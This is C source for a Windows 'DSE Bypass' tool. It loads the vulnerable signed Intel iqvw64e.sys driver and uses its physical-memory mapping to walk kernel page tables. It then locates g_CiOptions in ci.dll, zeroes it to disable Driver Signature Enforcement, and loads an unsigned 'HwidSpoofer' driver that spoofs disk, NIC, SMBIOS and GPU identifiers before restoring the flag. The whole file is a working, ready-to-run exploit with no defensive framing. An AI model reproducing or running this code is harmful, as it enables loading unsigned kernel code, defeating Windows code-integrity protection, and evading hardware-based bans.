/*
 * DSE Bypass - Windows Usermode
 * Patches g_CiOptions in ci.dll via vulnerable signed driver
 * then loads target kernel driver, then restores DSE.
 *
 * Supported vulnerable drivers:
 *   - Intel iqvw64e.sys (Network Adapter Diagnostic Driver)
 *
 * Usage: dse.exe <vuln_driver.sys> <target_driver.sys>
 */

#include <windows.h>
#include <winternl.h>
#include <stdio.h>

#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "advapi32.lib")

/*=== Intel iqvw64e.sys interface ===*/
#define INTEL_DEV_NAME  "\\\\.\\Nal"
#define INTEL_IOCTL_MAP   0x80862007
#define INTEL_IOCTL_UNMAP 0x80862008

#pragma pack(push, 1)
typedef struct {
    ULONG_PTR InterfaceType;
    ULONG_PTR BusNumber;
    ULONG_PTR AddressSpace;
    LARGE_INTEGER PhysicalAddress;
    ULONG Size;
    PVOID MappedAddress;
} INTEL_MAP_REQUEST;

typedef struct {
    PVOID MappedAddress;
} INTEL_UNMAP_REQUEST;
#pragma pack(pop)

/*=== Globals ===*/
static HANDLE g_VulnDevice = INVALID_HANDLE_VALUE;

/*=== PE helpers ===*/
#define PE_DOS_MAGIC 0x5A4D
#define PE_NT_MAGIC  0x00004550

static int AsciiCmp(const char *a, const char *b)
{
    while (*a && *a == *b) { a++; b++; }
    return (unsigned char)*a - (unsigned char)*b;
}

typedef struct {
    DWORD VirtualAddress;
    DWORD Size;
} MY_DATA_DIR;

static BOOLEAN PeHasExport(PBYTE base, ULONG regionSize, const char *name)
{
    if (regionSize < 0x1000) return FALSE;
    if (*(USHORT *)base != PE_DOS_MAGIC) return FALSE;

    DWORD peOff = *(DWORD *)(base + 0x3C);
    if (peOff + 0x120 > regionSize) return FALSE;
    if (*(DWORD *)(base + peOff) != PE_NT_MAGIC) return FALSE;

    USHORT magic = *(USHORT *)(base + peOff + 0x18);
    DWORD expRva, expSize;
    if (magic == 0x020B) { /* PE32+ */
        expRva = *(DWORD *)(base + peOff + 0x88);
        expSize = *(DWORD *)(base + peOff + 0x8C);
    } else {
        return FALSE;
    }

    if (expRva == 0 || expSize == 0 || expRva + expSize > regionSize)
        return FALSE;

    DWORD numNames = *(DWORD *)(base + expRva + 0x18);
    DWORD namesRva = *(DWORD *)(base + expRva + 0x20);
    if (namesRva == 0 || numNames == 0) return FALSE;

    DWORD *nameRvas = (DWORD *)(base + namesRva);
    for (DWORD i = 0; i < numNames && i < 4096; i++) {
        if (nameRvas[i] && nameRvas[i] < regionSize) {
            if (AsciiCmp((char *)(base + nameRvas[i]), name) == 0)
                return TRUE;
        }
    }
    return FALSE;
}

static DWORD PeGetExportRva(PBYTE base, ULONG regionSize, const char *name)
{
    DWORD peOff = *(DWORD *)(base + 0x3C);
    DWORD expRva = *(DWORD *)(base + peOff + 0x88);
    DWORD numNames = *(DWORD *)(base + expRva + 0x18);
    DWORD namesRva = *(DWORD *)(base + expRva + 0x20);
    DWORD ordsRva = *(DWORD *)(base + expRva + 0x24);
    DWORD funcsRva = *(DWORD *)(base + expRva + 0x1C);

    DWORD *nameRvas = (DWORD *)(base + namesRva);
    USHORT *ords = (USHORT *)(base + ordsRva);
    DWORD *funcs = (DWORD *)(base + funcsRva);

    for (DWORD i = 0; i < numNames && i < 4096; i++) {
        if (nameRvas[i] && nameRvas[i] < regionSize) {
            if (AsciiCmp((char *)(base + nameRvas[i]), name) == 0)
                return funcs[ords[i]];
        }
    }
    return 0;
}

/*=== Physical memory via Intel driver ===*/
static PVOID MapPhysical(ULONGLONG physAddr, ULONG size)
{
    INTEL_MAP_REQUEST req = {0};
    req.InterfaceType = 5; /* Internal */
    req.BusNumber = 0;
    req.AddressSpace = 0;
    req.PhysicalAddress.QuadPart = (LONGLONG)physAddr;
    req.Size = size;
    req.MappedAddress = NULL;

    DWORD bytes = 0;
    if (!DeviceIoControl(g_VulnDevice, INTEL_IOCTL_MAP,
                         &req, sizeof(req), &req, sizeof(req), &bytes, NULL))
        return NULL;

    return req.MappedAddress;
}

static void UnmapPhysical(PVOID addr)
{
    INTEL_UNMAP_REQUEST req = {0};
    req.MappedAddress = addr;
    DWORD bytes = 0;
    DeviceIoControl(g_VulnDevice, INTEL_IOCTL_UNMAP,
                    &req, sizeof(req), NULL, 0, &bytes, NULL);
}

static ULONGLONG ReadPhys8(ULONGLONG phys)
{
    PVOID mapped = MapPhysical(phys & ~0xFFFULL, 0x2000);
    if (!mapped) return 0;
    ULONGLONG val = *(ULONGLONG *)((PBYTE)mapped + (phys & 0xFFF));
    UnmapPhysical(mapped);
    return val;
}

static DWORD ReadPhys4(ULONGLONG phys)
{
    PVOID mapped = MapPhysical(phys & ~0xFFFULL, 0x2000);
    if (!mapped) return 0;
    DWORD val = *(DWORD *)((PBYTE)mapped + (phys & 0xFFF));
    UnmapPhysical(mapped);
    return val;
}

static void WritePhys4(ULONGLONG phys, DWORD value)
{
    PVOID mapped = MapPhysical(phys & ~0xFFFULL, 0x2000);
    if (!mapped) return;
    *(DWORD *)((PBYTE)mapped + (phys & 0xFFF)) = value;
    UnmapPhysical(mapped);
}

/*=== Virtual-to-Physical translation ===*/
static ULONGLONG VirtToPhys(ULONGLONG cr3, ULONGLONG va)
{
    ULONGLONG pml4e = ReadPhys8((cr3 & ~0xFFFULL) + ((va >> 39) & 0x1FF) * 8);
    if (!(pml4e & 1)) return 0;

    ULONGLONG pdpte = ReadPhys8((pml4e & 0xFFFFFFFFF000ULL) + ((va >> 30) & 0x1FF) * 8);
    if (!(pdpte & 1)) return 0;
    if (pdpte & 0x80) return (pdpte & 0xFFFFC0000000ULL) | (va & 0x3FFFFFFFULL);

    ULONGLONG pde = ReadPhys8((pdpte & 0xFFFFFFFFF000ULL) + ((va >> 21) & 0x1FF) * 8);
    if (!(pde & 1)) return 0;
    if (pde & 0x80) return (pde & 0xFFFFFFE00000ULL) | (va & 0x1FFFFFULL);

    ULONGLONG pte = ReadPhys8((pde & 0xFFFFFFFFF000ULL) + ((va >> 12) & 0x1FF) * 8);
    if (!(pte & 1)) return 0;
    return (pte & 0xFFFFFFFFF000ULL) | (va & 0xFFFULL);
}

/*=== Kernel module info via NtQuerySystemInformation ===*/
typedef struct {
    HANDLE Section;
    PVOID MappedBase;
    PVOID ImageBase;
    ULONG ImageSize;
    ULONG Flags;
    USHORT LoadOrderIndex;
    USHORT InitOrderIndex;
    USHORT LoadCount;
    USHORT OffsetToFileName;
    UCHAR FullPathName[256];
} MY_SYSTEM_MODULE;

typedef struct {
    ULONG NumberOfModules;
    MY_SYSTEM_MODULE Modules[1];
} MY_SYSTEM_MODULE_INFO;

#define SystemModuleInformation 11

static BOOLEAN GetKernelModuleInfo(const char *name, PVOID *outBase, ULONG *outSize)
{
    ULONG size = 0;
    NtQuerySystemInformation(SystemModuleInformation, NULL, 0, &size);
    if (size == 0) return FALSE;

    MY_SYSTEM_MODULE_INFO *info = (MY_SYSTEM_MODULE_INFO *)malloc(size);
    if (!info) return FALSE;

    NTSTATUS st = NtQuerySystemInformation(SystemModuleInformation, info, size, &size);
    if (st != 0) { free(info); return FALSE; }

    BOOLEAN found = FALSE;
    for (ULONG i = 0; i < info->NumberOfModules; i++) {
        char *modName = (char *)info->Modules[i].FullPathName + info->Modules[i].OffsetToFileName;
        if (_stricmp(modName, name) == 0) {
            if (outBase) *outBase = info->Modules[i].ImageBase;
            if (outSize) *outSize = info->Modules[i].ImageSize;
            found = TRUE;
            break;
        }
    }

    free(info);
    return found;
}

/*=== SCM driver loading ===*/
static BOOLEAN LoadDriverSCM(const wchar_t *path, const wchar_t *svcName)
{
    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (!scm) return FALSE;

    /* Clean up old service */
    SC_HANDLE old = OpenServiceW(scm, svcName, SERVICE_ALL_ACCESS);
    if (old) {
        SERVICE_STATUS ss;
        ControlService(old, SERVICE_CONTROL_STOP, &ss);
        DeleteService(old);
        CloseServiceHandle(old);
        Sleep(500);
    }

    SC_HANDLE svc = CreateServiceW(scm, svcName, svcName,
        SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START,
        SERVICE_ERROR_NORMAL, path, NULL, NULL, NULL, NULL, NULL);
    if (!svc) {
        CloseServiceHandle(scm);
        return FALSE;
    }

    BOOLEAN ok = StartServiceW(svc, 0, NULL) != FALSE;
    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return ok;
}

static void UnloadDriverSCM(const wchar_t *svcName)
{
    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (!scm) return;

    SC_HANDLE svc = OpenServiceW(scm, svcName, SERVICE_ALL_ACCESS);
    if (svc) {
        SERVICE_STATUS ss;
        ControlService(svc, SERVICE_CONTROL_STOP, &ss);
        DeleteService(svc);
        CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
}

/*=== Find and patch g_CiOptions ===*/
static ULONGLONG FindGCiOptions(ULONGLONG cr3, ULONGLONG ciBase, ULONG ciSize)
{
    /* Map ci.dll from physical memory */
    ULONGLONG ciPhys = VirtToPhys(cr3, ciBase);
    if (!ciPhys) {
        printf("[!] Failed to translate ci.dll VA to PA\n");
        return 0;
    }

    PVOID ciMapped = MapPhysical(ciPhys, ciSize < 0x200000 ? 0x200000 : ciSize);
    if (!ciMapped) {
        printf("[!] Failed to map ci.dll physical memory\n");
        return 0;
    }

    PBYTE base = (PBYTE)ciMapped;
    ULONG mapSize = ciSize < 0x200000 ? 0x200000 : ciSize;

    /* Find CiInitialize export */
    DWORD ciInitRva = PeGetExportRva(base, mapSize, "CiInitialize");
    if (ciInitRva == 0 || ciInitRva >= mapSize) {
        printf("[!] CiInitialize export not found\n");
        UnmapPhysical(ciMapped);
        return 0;
    }

    printf("[+] CiInitialize at RVA 0x%X\n", ciInitRva);

    /* Scan CiInitialize for: mov [rip+disp32], ecx (89 0D) or mov [rip+disp32], eax (89 05) */
    PBYTE func = base + ciInitRva;
    ULONG scanLen = 2048;
    if (ciInitRva + scanLen > mapSize)
        scanLen = mapSize - ciInitRva;

    ULONGLONG result = 0;
    for (ULONG i = 0; i + 6 <= scanLen; i++) {
        if (func[i] == 0x89 && (func[i+1] == 0x0D || func[i+1] == 0x05)) {
            INT32 disp = *(INT32 *)(func + i + 2);
            ULONG targetRva = ciInitRva + i + 6 + disp;
            if (targetRva < mapSize) {
                result = ciBase + targetRva;
                printf("[+] g_CiOptions candidate at VA 0x%llX (RVA 0x%X)\n", result, targetRva);
                break;
            }
        }
    }

    UnmapPhysical(ciMapped);
    return result;
}

/*=== Main ===*/
int wmain(int argc, wchar_t *argv[])
{
    printf("=== DSE Bypass v1.0 ===\n");
    printf("=== Vulnerable Driver -> Kernel Patch -> Load Driver ===\n\n");

    if (argc < 3) {
        printf("Usage: dse.exe <vuln_driver.sys> <target_driver.sys>\n\n");
        printf("Example: dse.exe iqvw64e.sys Kernel.sys\n\n");
        printf("Supported vuln drivers:\n");
        printf("  - Intel iqvw64e.sys (from Intel Network Adapter diag)\n");
        return 1;
    }

    wchar_t vulnPath[MAX_PATH], targetPath[MAX_PATH];
    GetFullPathNameW(argv[1], MAX_PATH, vulnPath, NULL);
    GetFullPathNameW(argv[2], MAX_PATH, targetPath, NULL);

    if (GetFileAttributesW(vulnPath) == INVALID_FILE_ATTRIBUTES) {
        printf("[!] Vuln driver not found: %ls\n", vulnPath);
        return 1;
    }
    if (GetFileAttributesW(targetPath) == INVALID_FILE_ATTRIBUTES) {
        printf("[!] Target driver not found: %ls\n", targetPath);
        return 1;
    }

    /* Step 1: Load vulnerable driver */
    printf("[1] Loading vulnerable driver...\n");
    if (!LoadDriverSCM(vulnPath, L"NalDrv")) {
        printf("[!] Failed to load vuln driver (error %lu)\n", GetLastError());
        printf("    Driver may be on the HVCI blocklist.\n");
        return 1;
    }
    printf("[+] Vulnerable driver loaded\n");

    g_VulnDevice = CreateFileA(INTEL_DEV_NAME, GENERIC_READ | GENERIC_WRITE,
        0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (g_VulnDevice == INVALID_HANDLE_VALUE) {
        printf("[!] Failed to open device %s (error %lu)\n", INTEL_DEV_NAME, GetLastError());
        UnloadDriverSCM(L"NalDrv");
        return 1;
    }
    printf("[+] Device handle acquired\n");

    /* Step 2: Get kernel module info */
    printf("\n[2] Finding kernel modules...\n");
    PVOID ntBase = NULL, ciBase = NULL;
    ULONG ntSize = 0, ciSize = 0;

    if (!GetKernelModuleInfo("ntoskrnl.exe", &ntBase, &ntSize)) {
        printf("[!] ntoskrnl.exe not found\n");
        goto cleanup;
    }
    printf("[+] ntoskrnl.exe: 0x%llX (size 0x%X)\n", (ULONGLONG)ntBase, ntSize);

    if (!GetKernelModuleInfo("CI.dll", &ciBase, &ciSize)) {
        if (!GetKernelModuleInfo("ci.dll", &ciBase, &ciSize)) {
            printf("[!] CI.dll not found\n");
            goto cleanup;
        }
    }
    printf("[+] CI.dll: 0x%llX (size 0x%X)\n", (ULONGLONG)ciBase, ciSize);

    /* Step 3: Get System process CR3 */
    printf("\n[3] Getting system CR3...\n");

    /* Find PsInitialSystemProcess in ntoskrnl */
    /* We map ntoskrnl from physical memory to find the export */
    ULONGLONG ntPhys = 0;

    /* Scan physical memory for ntoskrnl */
    printf("[..] Scanning physical memory for ntoskrnl...\n");
    for (ULONGLONG pa = 0x1000000; pa < 0x80000000ULL; pa += 0x200000) {
        PVOID chunk = MapPhysical(pa, 0x200000);
        if (!chunk) continue;

        for (ULONG off = 0; off < 0x200000; off += 0x1000) {
            PBYTE page = (PBYTE)chunk + off;
            if (page[0] == 'M' && page[1] == 'Z') {
                /* Quick check: is this ntoskrnl? Check for known export */
                DWORD peOff = *(DWORD *)(page + 0x3C);
                if (peOff < 0x800 && peOff + 0x120 < 0x200000 - off) {
                    if (*(DWORD *)(page + peOff) == PE_NT_MAGIC) {
                        ULONG checkSize = 0x200000 - off;
                        if (PeHasExport(page, checkSize, "PsInitialSystemProcess")) {
                            ntPhys = pa + off;
                            printf("[+] ntoskrnl at phys 0x%llX\n", ntPhys);
                            break;
                        }
                    }
                }
            }
        }
        UnmapPhysical(chunk);
        if (ntPhys) break;
    }

    if (!ntPhys) {
        printf("[!] Failed to find ntoskrnl in physical memory\n");
        goto cleanup;
    }

    /* Calculate VA-to-PA offset for ntoskrnl */
    LONGLONG vaToPhysOffset = (LONGLONG)ntPhys - (LONGLONG)(ULONGLONG)ntBase;

    /* Read PsInitialSystemProcess pointer from ntoskrnl */
    PVOID ntMapped = MapPhysical(ntPhys, ntSize < 0x1000000 ? ntSize : 0x1000000);
    if (!ntMapped) {
        printf("[!] Failed to map ntoskrnl\n");
        goto cleanup;
    }

    DWORD psInitRva = PeGetExportRva((PBYTE)ntMapped, ntSize, "PsInitialSystemProcess");
    UnmapPhysical(ntMapped);

    if (!psInitRva) {
        printf("[!] PsInitialSystemProcess export not found\n");
        goto cleanup;
    }

    ULONGLONG psInitVA = (ULONGLONG)ntBase + psInitRva;
    ULONGLONG psInitPA = (ULONGLONG)((LONGLONG)psInitVA + vaToPhysOffset);
    ULONGLONG eprocessVA = ReadPhys8(psInitPA);
    printf("[+] EPROCESS (System): 0x%llX\n", eprocessVA);

    /* Read DirectoryTableBase (CR3) at EPROCESS + 0x28 */
    ULONGLONG cr3PA = (ULONGLONG)((LONGLONG)eprocessVA + vaToPhysOffset) + 0x28;
    ULONGLONG cr3 = ReadPhys8(cr3PA);
    printf("[+] CR3: 0x%llX\n", cr3);

    /* Verify: translate ntoskrnl VA back and check */
    ULONGLONG verifyPA = VirtToPhys(cr3, (ULONGLONG)ntBase);
    if (verifyPA != ntPhys) {
        printf("[!] CR3 verification failed (expected 0x%llX, got 0x%llX)\n", ntPhys, verifyPA);
        printf("[!] Trying direct offset method instead...\n");
        /* Fall back: use the VA-to-PA offset directly */
    } else {
        printf("[+] CR3 verified OK\n");
    }

    /* Step 4: Find and patch g_CiOptions */
    printf("\n[4] Patching g_CiOptions...\n");
    ULONGLONG gCiOptionsVA = FindGCiOptions(cr3, (ULONGLONG)ciBase, ciSize);
    if (!gCiOptionsVA) {
        /* Fallback: try with direct offset */
        printf("[..] Trying direct offset method...\n");
        ULONGLONG ciPhysDirect = (ULONGLONG)((LONGLONG)(ULONGLONG)ciBase + vaToPhysOffset);
        PVOID ciDirect = MapPhysical(ciPhysDirect, ciSize < 0x200000 ? 0x200000 : ciSize);
        if (ciDirect) {
            DWORD ciInitRva = PeGetExportRva((PBYTE)ciDirect, ciSize, "CiInitialize");
            if (ciInitRva) {
                PBYTE func = (PBYTE)ciDirect + ciInitRva;
                ULONG scanLen = 2048;
                for (ULONG i = 0; i + 6 <= scanLen; i++) {
                    if (func[i] == 0x89 && (func[i+1] == 0x0D || func[i+1] == 0x05)) {
                        INT32 disp = *(INT32 *)(func + i + 2);
                        ULONG targetRva = ciInitRva + i + 6 + disp;
                        gCiOptionsVA = (ULONGLONG)ciBase + targetRva;
                        printf("[+] g_CiOptions (direct): 0x%llX\n", gCiOptionsVA);
                        break;
                    }
                }
            }
            UnmapPhysical(ciDirect);
        }
    }

    if (!gCiOptionsVA) {
        printf("[!] g_CiOptions not found\n");
        goto cleanup;
    }

    /* Read current value */
    ULONGLONG ciOptPhys = VirtToPhys(cr3, gCiOptionsVA);
    if (!ciOptPhys) {
        ciOptPhys = (ULONGLONG)((LONGLONG)gCiOptionsVA + vaToPhysOffset);
    }

    DWORD originalCiOptions = ReadPhys4(ciOptPhys);
    printf("[+] Current g_CiOptions = 0x%X\n", originalCiOptions);

    /* Patch to 0 */
    WritePhys4(ciOptPhys, 0);
    DWORD verify = ReadPhys4(ciOptPhys);
    printf("[+] Patched g_CiOptions = 0x%X (should be 0)\n", verify);

    if (verify != 0) {
        printf("[!] Patch verification failed\n");
        goto cleanup;
    }

    /* Step 5: Load target driver */
    printf("\n[5] Loading target driver...\n");
    if (!LoadDriverSCM(targetPath, L"HwidSpoofer")) {
        DWORD err = GetLastError();
        printf("[!] Failed to load target driver (error %lu)\n", err);
        /* Restore DSE */
        WritePhys4(ciOptPhys, originalCiOptions);
        printf("[+] g_CiOptions restored to 0x%X\n", originalCiOptions);
        goto cleanup;
    }
    printf("[+] Target driver loaded! HWID spoofing active.\n");

    /* Step 6: Restore DSE */
    printf("\n[6] Restoring DSE...\n");
    WritePhys4(ciOptPhys, originalCiOptions);
    printf("[+] g_CiOptions restored to 0x%X\n", originalCiOptions);

    /* Cleanup vuln driver */
    CloseHandle(g_VulnDevice);
    g_VulnDevice = INVALID_HANDLE_VALUE;
    UnloadDriverSCM(L"NalDrv");
    printf("[+] Vulnerable driver unloaded\n");

    printf("\n========================================\n");
    printf("  DSE BYPASS + DRIVER LOAD: SUCCESS\n");
    printf("  All HWID spoofs are now active.\n");
    printf("  Disk/NIC/SMBIOS/GPU spoofed.\n");
    printf("========================================\n\n");
    printf("Press Enter to UNLOAD spoofer driver and exit...\n");
    getchar();

    UnloadDriverSCM(L"HwidSpoofer");
    printf("[+] Spoofer driver unloaded. Done.\n");
    return 0;

cleanup:
    if (g_VulnDevice != INVALID_HANDLE_VALUE) {
        CloseHandle(g_VulnDevice);
        g_VulnDevice = INVALID_HANDLE_VALUE;
    }
    UnloadDriverSCM(L"NalDrv");
    printf("[!] DSE bypass failed.\n");
    return 1;
}
